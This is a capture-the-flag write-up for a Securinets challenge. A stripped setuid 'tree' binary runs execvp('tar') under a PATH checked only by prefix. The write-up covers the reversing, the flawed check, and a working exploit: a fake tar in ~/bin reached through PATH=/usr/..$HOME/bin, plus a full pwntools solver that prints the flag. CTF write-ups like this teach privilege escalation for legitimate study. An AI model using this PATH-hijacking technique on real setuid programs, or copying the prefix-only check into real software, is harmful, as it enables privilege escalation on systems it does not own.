# Tree Writeup
**Description:**
What in the blue hell are these Rust rewrites I've seen nowadays? Every coreutil is getting "rewritten in Rust", so I rewrote tree too. In C, like a real one. It even has its own account so it can keep your archives safe.

`nc 48.220.32.75 1337`

**Author:** [OTC](https://www.linkedin.com/in/mohamed-gharbi-a4196b325)

**Attachment:**
[tree](tree)

![image1](Screenshots/image1.png)

**Flag:** `Securinets{tr33_w4lk3d_1nt0_y0ur_P4TH}`

## Solution

We get one file, `tree`, and a remote service.

## **1. Identifying the File**

We start with `DIE`:

![image2](Screenshots/image2.png)

It is a **64-bit ELF** (14.06 KiB), position independent (`DYN`), compiled with **GCC 12.2.0 on Debian 12** in **C**, and linked against **glibc**. The functions in IDA have no names, so the binary is stripped.

## **2. The Remote Service**

We connect with `nc 48.220.32.75 1337` and get a shell:

![image3](Screenshots/image3.png)

Looking around:

![image4](Screenshots/image4.png)

The flag is at `/flag.txt`, but it belongs to the user `tree` and has mode `-r--------`, so only `tree` can read it. `cat` gives `Permission denied`. The `.dockerenv` file shows we are inside a container.

The binary we were given is installed as a setuid program owned by that same user:

```
$ id
uid=40000(player) gid=40000(player) groups=40000(player)
$ ls -l /usr/local/bin/tree
-rwsr-sr-x 1 tree tree 14400 ... /usr/local/bin/tree
$ tree -h
usage: tree [-d] [-L level] [path]
  -d        list directories only
  -L level  descend at most level directories
```

**Key Concepts:**
- **setuid / setgid**: when a program with the `s` bit runs, its effective user (and group) becomes the owner of the file instead of the user who started it. Any code we make `tree` run can read the flag.
- **Real and effective ids**: the real uid stays the caller (`player`), the effective uid is the file owner (`tree`). A careful setuid program drops back to the real uid for everything the caller should not be allowed to do.

So the goal is to make `tree` do something for us while it still has the rights of `tree`.

## **3. Reversing main**

![image5](Screenshots/image5.png)

The `getopt` string is `"dL:hz:"`. The usage text lists `-d` and `-L`, and `-h` prints it, but there is a fourth option that the help does not mention: **`-z`**, which takes an argument and saves it (`v14 = optarg`).

The rest of `main` does what a careful setuid program should for the listing part: it switches its effective ids back to the caller (`setegid(getgid())`, `seteuid(getuid())`), prints the tree of the given folder with our own rights, and only then, if `-z` was given, takes the `tree` user back and calls `sub_16FB(path, name)`.

## **4. The Archive Function**

![image6](Screenshots/image6.png)

`sub_16FB` is an archive feature:
1. It reads `PATH` with `getenv` and passes it to `sub_157E`. If that returns 0, it prints `tree: unsafe PATH`.
2. It passes our `-z` name to `sub_1662`, which allows only `[A-Za-z0-9_-]` and at most 32 characters. Otherwise it prints `tree: bad archive name`.
3. It builds the output path `/srv/tree/archives/<uid>-<name>.tar.gz` and forks.

The child is where it gets interesting:

![image7](Screenshots/image7.png)

```c
ruid = geteuid();
rgid = getegid();
if ( setresgid(rgid, rgid, rgid) == 0 && setresuid(ruid, ruid, ruid) == 0 )
{
  umask(0x3Fu);
  clearenv();
  setenv("PATH", value, 1);
  file[0] = "tar";
  file[1] = "-czf";
  file[2] = v13;
  file[3] = "-C";
  file[4] = a1;
  file[5] = ".";
  file[6] = nullptr;
  execvp("tar", file);
```

- `setresgid` and `setresuid` set the real, effective and saved ids **all** to `tree`. Whatever runs next is fully `tree`, and even `/bin/sh` will not drop the privileges.
- `clearenv()` wipes the environment, so `LD_PRELOAD`, `TAR_OPTIONS` and friends are gone. Then it puts back only `PATH`, the value that passed the check.
- `v13` is the archive path `/srv/tree/archives/<uid>-<name>.tar.gz` and `a1` is the folder we listed.
- `execvp("tar", ...)` runs `tar` by **name**, not by full path.

**Key Concept:**
- **`execvp` and `PATH`**: when the program name has no `/` in it, `execvp` tries each directory of `PATH` in order and runs the first `tar` it can execute. Whoever controls `PATH` controls which `tar` runs.

The other inputs are closed. The name only allows `[A-Za-z0-9_-]`. The folder goes after `-C` and is followed by `.`, so it cannot inject `tar` options. The parent only waits for the child and prints `archived to ...` or `tree: archive failed`:

![image8](Screenshots/image8.png)

So `PATH` is the only way in, and it has to get past `sub_157E`.

## **5. The PATH Check**

![image9](Screenshots/image9.png)

`sub_157E` splits `PATH` on `:` (58) with `strchrnul` and checks every entry:
- An empty entry (`i == s`) is refused. An empty entry means the current folder, so `::`, a leading `:` or a trailing `:` all fail.
- An entry must start with `/usr/`, be exactly `/bin`, or start with `/bin/`. Anything else, such as `~/bin`, `.` or `/tmp`, is refused.

The check compares the first 4 or 5 bytes and nothing else. It never resolves the entry with `realpath`, so `..` is allowed after the prefix:

```
/usr/../home/player/bin    starts with /usr/, and is really /home/player/bin
```

That passes the check and points `execvp` at a folder we control.

The same check in the source code, for reference:

```c
static int path_is_safe(const char *path) {
    const char *p = path;
    while (1) {
        const char *end = strchrnul(p, ':');
        size_t n = end - p;
        if (n == 0)
            return 0;
        if (!(n >= 5 && strncmp(p, "/usr/", 5) == 0) &&
            !(n == 4 && strncmp(p, "/bin", 4) == 0) &&
            !(n > 4 && strncmp(p, "/bin/", 5) == 0))
            return 0;
        if (*end == '\0')
            return 1;
        p = end + 1;
    }
}
```

## **6. Exploitation**

The plan: put a fake `tar` in `~/bin` that prints the flag, then run `tree -z` with a `PATH` whose first entry is `/usr/..$HOME/bin`.

```sh
mkdir -p ~/bin
printf '#!/bin/sh\ncat /flag.txt\n' > ~/bin/tar
chmod 755 ~/bin/tar ~/bin
chmod 711 ~
PATH=/usr/..$HOME/bin:$PATH
tree -L 1 -z x /srv
```

![image10](Screenshots/image10.png)

`tree` lists `/srv` with our rights, takes the `tree` user back, checks the `PATH` (it starts with `/usr/`, so it passes), and its child runs `execvp("tar")` as `tree`. The first `tar` found is ours, which prints the flag. Our script exits with 0, so `tree` even reports `archived to /srv/tree/archives/40000-x.tar.gz`.

Notes on each step:
- `printf` with `\n` writes the two lines of the script. `cat` is found because `PATH` still contains the normal folders after ours.
- `chmod 755 ~/bin/tar ~/bin` makes the script executable and the folder enterable by everyone, including `tree`.
- **`chmod 711 ~` is the trap.** The home folder is mode 700. Our `tar` runs as `tree`, which cannot enter our home without the execute bit. `execvp` then skips our entry without any error and runs the real `/usr/bin/tar`. The `1` for others allows passing through the folder without listing it.
- `$PATH` stays at the end so the shell still finds `tree`, `cat` and the rest.
- `-L 1` only keeps the listing short.

Other prefixes work the same way. In this container `/bin` is a symlink to `usr/bin` (visible in the `ls -la /` above), so `/bin/..` is `/usr`, and one more `..` is needed: `PATH=/bin/../../tmp/mydir:/usr/bin:/bin`. `/dev/shm` is mounted `noexec`, so a `tar` placed there is skipped.

## **7. Remote Solver**

`solve.py` does the same steps over the network with pwntools:

```python
from pwn import *

import re
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337
PROMPT = b"$ "

context.log_level = "info"


def run(io, cmd):
    io.sendline(cmd.encode())
    return io.recvuntil(PROMPT).decode(errors="replace")


def main():
    io = remote(HOST, PORT)
    io.recvuntil(PROMPT)

    run(io, "mkdir -p ~/bin && printf '#!/bin/sh\\ncat /flag.txt\\n' > ~/bin/tar")
    run(io, "chmod 755 ~/bin/tar ~/bin && chmod 711 ~")

    out = run(io, "PATH=/usr/..$HOME/bin:$PATH tree -L 1 -z x /srv")
    io.close()

    flag = re.search(r"Securinets\{[^}]*\}", out)
    if not flag:
        log.failure(out)
        sys.exit(1)
    log.success(flag.group())


if __name__ == "__main__":
    main()
```

Line by line:

| Code | What it does |
|---|---|
| `from pwn import *` | pwntools: `remote`, `context`, `log` |
| `import re`, `import sys` | `re` finds the flag in the output, `sys` reads the arguments |
| `HOST = ...`, `PORT = ...` | host and port from the command line, `127.0.0.1:1337` by default |
| `PROMPT = b"$ "` | the shell prompt the server sets (`PS1='$ '`); every command ends when it shows up again |
| `context.log_level = "info"` | pwntools prints the connection and the result, not every byte |
| `def run(io, cmd)` | sends one shell command, waits for the next prompt, and returns everything printed in between |
| `io = remote(HOST, PORT)` | opens the TCP connection, the same as `nc` |
| `io.recvuntil(PROMPT)` | skips the welcome line and waits for the first prompt |
| `mkdir -p ~/bin && printf '#!/bin/sh\ncat /flag.txt\n' > ~/bin/tar` | writes the fake `tar`. The `\\n` in Python becomes `\n` for `printf`, which turns it into a newline |
| `chmod 755 ~/bin/tar ~/bin` | makes the script executable and the folder enterable, so `tree` can run it |
| `chmod 711 ~` | lets `tree` pass through the home (mode 700 by default); without it, `execvp` skips our folder and the real `tar` runs |
| `PATH=/usr/..$HOME/bin:$PATH` | the bypass: starts with `/usr/`, so the check passes, and resolves to `/home/player/bin`, so our `tar` is found first |
| `tree -L 1 -z x /srv` | runs the setuid `tree`. `-L 1` keeps the listing short, `-z x` turns on the hidden archive option with the name `x`, which calls `execvp("tar")` as `tree` |
| `io.close()` | closes the connection; the server then removes our container |
| `re.search(r"Securinets\{[^}]*\}", out)` | picks the flag out of the listing |
| `log.failure(out)` and `sys.exit(1)` | if no flag came back, prints what the server said and exits with an error |
| `log.success(flag.group())` | prints the flag |

```powershell
PS C:\Users\Mohamed\Downloads> python solve.py 48.220.32.75 1337
[+] Opening connection to 48.220.32.75 on port 1337: Done
[*] Closed connection to 48.220.32.75 port 1337
[+] Securinets{tr33_w4lk3d_1nt0_y0ur_P4TH}
```

![image11](Screenshots/image11.png)

```
Securinets{tr33_w4lk3d_1nt0_y0ur_P4TH}
```
